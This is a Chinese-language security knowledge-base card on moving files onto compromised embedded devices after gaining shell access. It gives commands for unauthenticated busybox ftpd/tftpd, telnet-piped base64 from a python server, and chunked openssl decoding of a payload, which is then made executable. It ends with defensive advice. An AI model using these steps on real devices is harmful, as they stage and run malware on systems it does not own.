---
id: iot-embedded-file-upload-busybox-ftpd-openssl-base64
title: 嵌入式设备仅获 shell/telnet 时的文件上传：busybox ftpd/tftpd 起服务、python 临时服务器与 openssl base64 分段解码
type: scenario
domain: iot
path: iot
technique: embedded-shell-file-upload-busybox-openssl-base64
tags:
- iot
- embedded
- post-exploitation
- file-transfer
- busybox
- ftpd
- tftpd
- telnet
- openssl
- base64
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: verifier-V1266
  verified_at: '2026-12-14T18:51:41+08:00'
  notes: 已对照原文核对（原文无图片）：busybox ftpd 无认证、tcpsvd 0 21 ftpd -w /ftp_dir 与 inetd.conf 两种起法、udpsvd -vE 0 69 tftpd -c + tftp -p/-g、python socket 临时服务器 + telnet|tee+tail -n +4+base64 -d、openssl enc -base64 -d 每行 64 字符且约 2000 行分块追加、telnetlib 自动化均与原文一致。原文无组件版本标记，未设 affected_versions。未验证点：未在设备环境复现。
url: /docs/iot/iot-embedded-file-upload-busybox-ftpd-openssl-base64/
draft: false
kb_aliases:
- 嵌入式传文件
- busybox ftpd 上传
- busybox tftpd 上传
- openssl base64 解码上传
- telnet 传二进制
- 无工具文件上传
- 后渗透文件传输
---

## 一句话结论

拿到嵌入式设备的 shell/telnet 权限后往往需要上传二进制（busybox、木马等），但设备常常没有 ftp/ssh/scp/wget：可以按可用条件选路——busybox 带 `ftpd` 就用 `tcpsvd`/inetd 起无认证 FTP 上传，带 `tftpd` 就用 `udpsvd` 起 TFTP，带 python 就用临时 socket 服务器把文件 base64 经 telnet 管道落盘解码；只有 telnet、连 base64 工具都没有时，用 `echo "...base64 分段..." | openssl enc -base64 -d >> 文件` 分段还原二进制。

## 原理

- **嵌入式设备的传输面取决于 busybox 编译了哪些 applet**：`busybox --list` 可查；ftpd/tftpd 在多数固件中可用，且 busybox 的 ftpd 默认无身份验证，只要进程有写权限目录即可上传。
- **ftpd 两种起法**：inetd 配置 `21 stream tcp nowait root ftpd ftpd -w /ftp_dir` 后启动 `/usr/sbin/inetd &`；或独立守护 `tcpsvd 0 21 ftpd -w /ftp_dir`（`-w` 允许上传，`-t`/`-T` 控制空闲超时）。
- **tftpd**：`udpsvd -vE 0 69 tftpd -c /tftp_dir &` 起 UDP 69 端口服务，客户端 `busybox tftp -l 本地 -r 远端 -p <服务器>` 上传（`-g` 为下载）；无认证、无目录隔离。
- **python 临时服务器**：设备有 python 时，用 socket 起一个端口，把目标文件的 base64 通过连接输出；设备端 `telnet <服务器> <port> | tee > temp.txt` 接流，`tail -n +4` 跳过 telnet 登录横幅，`base64 -d` 还原二进制。本质是把二进制转成可安全穿过文本通道的 base64 流再落盘。
- **openssl 兜底**：openssl 通常自带 base64 编解码（`openssl enc -base64`），即使 busybox 没编入 base64 applet 也能用。约束是：每行需 64 字符并带换行；一次 `echo` 最多约 2000 行，超过要分块追加（`>>`）；telnet 下用 `echo "` 开一个跨行引号，把分块内容逐行敲入，最后 `" | openssl enc -base64 -d >> 文件` 闭合并解码。
- **为什么这些方法有效**：上传动作复用设备已有服务或 shell 自带的解释器，不依赖入站管理端口或额外工具；对设备而言只是普通命令执行与文件写入，绕过"无文件传输通道"的限制。

## 触发条件

- 已获得设备命令执行（telnet/shell/串口），且目标目录可写（如 `/tmp`、`/ftp_dir`）。
- 设备为 busybox 环境（Linux 嵌入式常见）；相应 applet 或 python/openssl 至少有一种可用。
- 设备防火墙未限制本机起监听端口（ftpd/tftpd 方案需要入站访问）。

## 利用步骤

1. `busybox --list`、`which python openssl` 盘点可用工具，选传输方案。
2. **ftpd**：`mkdir /ftp_dir; tcpsvd 0 21 ftpd -w /ftp_dir`（或改 inetd.conf 后 `/usr/sbin/inetd &`），攻击机 `ftp` 匿名上传，`chmod +x` 后执行。
3. **tftpd**：设备 `udpsvd -vE 0 69 tftpd -c /tftp_dir &`，攻击机 `tftp -p -l payload <设备IP>` 上传。
4. **python 服务器**：在可运行 python 的一端起 socket 服务器输出文件 base64；设备端 `telnet <服务器> 55555 | tee > temp.txt`，`tail -n +4 temp.txt > temp2.txt`，`base64 -d < temp2.txt > payload`。
5. **仅 telnet + openssl**：攻击机把 payload base64 后按 64 字符换行、每 2000 行分块；设备端对每块执行 `echo "` + 逐行粘贴 + `" | openssl enc -base64 -d >> /tmp/payload`；全部块传完后 `chmod +x /tmp/payload` 校验运行。
6. 用 python `telnetlib` 脚本自动化第 5 步的逐行发送（登录、写 2000 行、闭合解码、exit、读回显）。

## PoC

```sh
# 1) busybox ftpd（无认证，可上传）
tcpsvd 0 21 ftpd -w /ftp_dir
# 或 /etc/inetd.conf: 21 stream tcp nowait root ftpd ftpd -w /ftp_dir
/usr/sbin/inetd &

# 2) busybox tftpd
udpsvd -vE 0 69 tftpd -c /tftp_dir &
busybox tftp -l test.txt -r test.txt -p 192.168.1.100   # 上传

# 3) 设备端接 python 临时服务器并解码
telnet 127.0.0.1 55555 | tee > temp.txt
tail -n +4 temp.txt > temp2.txt
base64 -d < temp2.txt | tee > test.bin

# 4) 仅 telnet 时用 openssl 分段解码（每行 64 字符，每块 ≤2000 行）
# echo "
# f0VMRgEBAQAAAAAAAAAAAAMACAABAAAAAAYAADQAAABMEwAABxAAcDQAIAAKACgA
# IgAhAAYAAAA0AAAANAAAADQAAABAAQAAQAEAAAUAAAAEAAAAAwAAAHQBAAB0AQAA
# ...
# " | openssl enc -base64 -d >> /tmp/busybox_bak
```

## 变体与关联

- 其他常见通道：设备带 `nc` 可 `nc -lp 4444 > file` 反向接收；带 `wget`/`curl` 可从攻击机 HTTP 拉取；带 ssh/scp/sftp 直接传；串口可用 xmodem/ymodem；这些依赖具体 applet。
- 与"上传接口漏洞"类卡片不同：本卡是**已控设备后的传输手法**，不涉及 Web 上传解析或权限绕过。
- 分段 base64 + 解释器解码的思路可迁移到任何只有文本通道（串口、telnet、DNS/ICMP 隧道受限）的环境。

## 检测与防御

- 设备固件裁剪 busybox，去掉 ftpd/tftpd；禁用 inetd/tcpsvd/udpsvd 自启动；关闭 telnet 改用 SSH。
- 监控设备上新起的监听端口（21/69/高位端口）与异常出站连接；对 `/tmp`、Web 目录等可写路径做完整性监控。
- 限制 shell 用户的写权限与可执行目录；启用只读根文件系统与固件签名校验。
